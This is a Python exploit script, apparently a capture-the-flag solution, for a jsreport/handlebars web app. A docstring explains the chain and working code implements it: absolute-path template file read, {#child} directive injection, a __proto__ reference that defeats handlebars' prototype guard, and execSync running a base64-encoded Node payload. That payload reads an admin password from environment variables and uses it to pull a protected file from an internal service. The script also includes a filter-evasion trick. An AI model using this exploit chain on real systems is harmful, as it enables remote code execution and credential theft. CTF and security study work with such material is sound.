#!/usr/bin/env python3
"""Exam Score (CSCV2026 web, 500) - exploit.

Chain (all verified locally):
  1. POST /api/export  template=/app/server/mail.js
     `loadTemplate` does path.resolve(TEMPLATES_DIR, name) and only blocks '..',
     so an ABSOLUTE name escapes the templates dir -> arbitrary file read in the
     app container becomes the jsreport template CONTENT.
     mail.js is NUL-free and contains a TRIPLE-stache `{{{name}}}`, so data.name
     is emitted raw/unescaped into the rendered HTML ( `=` survives; `<` never can ).
  2. data.name = "{#child <T> @template.engine=handlebars @template.recipe=html
                   @template.content=<payload>}"
     jsreport-child-templates rescans the rendered output for {#child}. Braces are
     illegal inside the directive ([^{}]*), so the payload's { } are sent as the JSON
     escapes { } - applyParameters does JSON.parse('"'+rawValue+'"').
     REQUIREMENT: <T> must already exist in jsreport's template store, otherwise
     childTemplates.js:150 returns before applyParameters.  <-- the one open gap
  3. The child renders OUR handlebars. data.P = {"$ref":"__proto__"} abuses
     jsreport-core resolveReferences.js:30 (`ref in byid` on a bare {}), handing the
     template the host realm's real Object.prototype as an OWN data property, which
     defeats handlebars 4.7.6's prototype-access guard.
     Object.prototype -> constructor (own) -> Object -> getPrototypeOf(Object) ->
     Function.prototype -> getOwnPropertyDescriptor(...,'constructor').value ->
     host Function. #each over the descriptor makes `this` = Function, so
     `this.prototype.apply` is own->own and handlebars calls it as
     .call(this=Function, 0, codeArray, options) -> Function.apply(0,[code])
     (apply ignores the trailing options object). #with then INVOKES it.
     The handlebars engine runs in the HOST realm of jsreport's render child
     process - NOT inside vm2 - so this is direct RCE, no sandbox escape needed.
  4. The payload reads process.env.extensions_authentication_admin_password (the
     internal-storage HMAC key), GETs /challenge for a nonce and POSTs /assets/
     with Origin: http://diemthi/ + X-Asset-Nonce + X-Report-Proof. assets.txt
     (the flag on the real deployment) is returned into the PDF.
"""
import base64, json, subprocess, sys, urllib.error, urllib.parse, urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000"
CHILD_TEMPLATE = sys.argv[2] if len(sys.argv) > 2 else "zz1"

INNER_JS = r"""
var http = require('http');
var crypto = require('crypto');
var pass = process.env.extensions_authentication_admin_password;
var H = 'internal-storage';
http.get({host:H, port:80, path:'/challenge'}, function (r) {
  var b = '';
  r.on('data', function (d) { b += d; });
  r.on('end', function () {
    var nonce = JSON.parse(b).nonce;
    var proof = crypto.createHmac('sha256', pass).update(nonce).digest('hex');
    var req = http.request({host:H, port:80, path:'/assets/', method:'POST', headers:{
      'Origin':'http://diemthi/', 'X-Asset-Nonce':nonce, 'X-Report-Proof':proof, 'Content-Length':'0'
    }}, function (r2) {
      var c = '';
      r2.on('data', function (d) { c += d; });
      r2.on('end', function () { console.log('STATUS=' + r2.statusCode + ' ASSET=' + c); });
    });
    req.on('error', function (e) { console.log('ERR2=' + e.message); });
    req.end();
  });
}).on('error', function (e) { console.log('ERR1=' + e.message); });
"""

# sanitize.js strips the case-insensitive word "secret" from every string, so make
# sure the base64 blob never contains it.
pad = b""
while True:
    b64 = base64.b64encode(INNER_JS.encode() + pad).decode()
    if "secret" not in b64.lower():
        break
    pad += b"\n"

code = ("return process.mainModule.require('child_process')"
        ".execSync(\"echo %s | base64 -d | node\").toString()" % b64)

payload = ("{{#each (P.constructor.getOwnPropertyDescriptor "
           "(P.constructor.getPrototypeOf (lookup P \"constructor\")) \"constructor\")}}"
           "{{#if this.name}}{{#with (this.prototype.apply 0 ../code)}}"
           "[[[{{{this}}}]]]{{/with}}{{/if}}{{/each}}")

# braces are illegal inside the {#child} capture group; " must be JSON-escaped;
# a literal " @" would split the parameter list, and the template name must not
# appear as a substring (applyParameters does p1.replace(templateName, '')).
esc = (payload.replace("\\", "\\\\").replace('"', '\\"')
              .replace("{", "\\u007b").replace("}", "\\u007d"))
assert " @" not in esc and "{" not in esc and "}" not in esc and CHILD_TEMPLATE not in esc

directive = ("{#child %s @template.engine=handlebars @template.recipe=html"
             " @template.content=%s}" % (CHILD_TEMPLATE, esc))

data = {"$id": "1", "id": "1", "name": directive, "dob": "01/01/2000",
        "scores": [], "average": "0",
        "P": {"$ref": "__proto__"}, "code": [code]}

body = urllib.parse.urlencode({"template": "/app/server/mail.js",
                               "data": json.dumps(data)}).encode()
try:
    resp = urllib.request.urlopen(
        urllib.request.Request(BASE + "/api/export", data=body, method="POST"), timeout=180)
    raw, ctype = resp.read(), resp.headers.get("Content-Type", "")
except urllib.error.HTTPError as err:
    raw, ctype = err.read(), err.headers.get("Content-Type", "")

if "pdf" not in ctype:
    print("no pdf:", raw.decode("utf8", "replace")[:500])
    raise SystemExit(1)

with open("out.pdf", "wb") as fh:
    fh.write(raw)
text = subprocess.run(["pdftotext", "-layout", "out.pdf", "-"],
                      capture_output=True).stdout.decode("utf8", "replace")
start, end = text.find("[[["), text.find("]]]")
print(text[start:end + 3] if start >= 0 else "marker not found; full text:\n" + text)
